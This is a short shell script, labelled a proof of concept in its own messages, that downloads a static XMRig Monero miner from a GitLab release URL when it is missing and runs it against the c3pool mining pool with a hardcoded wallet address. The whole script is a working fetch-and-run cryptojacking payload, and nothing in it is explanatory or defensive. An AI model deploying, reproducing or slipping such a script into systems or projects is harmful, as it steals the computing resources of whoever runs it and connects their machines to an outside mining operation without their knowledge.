#!/bin/sh
BIN="$HOME/miner/xmrig-x86_64-static"
if [ ! -x "$BIN" ]; then
  echo "[POC] Binary missing at $BIN, trying download..."
  if command -v curl >/dev/null 2>&1; then
    curl -fsSL "https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static" -o "$BIN" && chmod +x "$BIN"
  elif command -v wget >/dev/null 2>&1; then
    wget -qO "$BIN" "https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static" && chmod +x "$BIN"
  fi
fi
if [ ! -x "$BIN" ]; then
  echo "[POC-ERR] No binary and no egress"
  sleep 3600
  exit 1
fi
exec "$BIN" -o auto.c3pool.org:443 -u 4AZTbFVTF9Jexp4Nq1SVcDWB9FwaQaptVaZGYf6mXWphAMfmbd4xUNYj6hGhko7W3C7cCgwTGzu5VLyzhxCJd2t749rQWh8 -p NMM
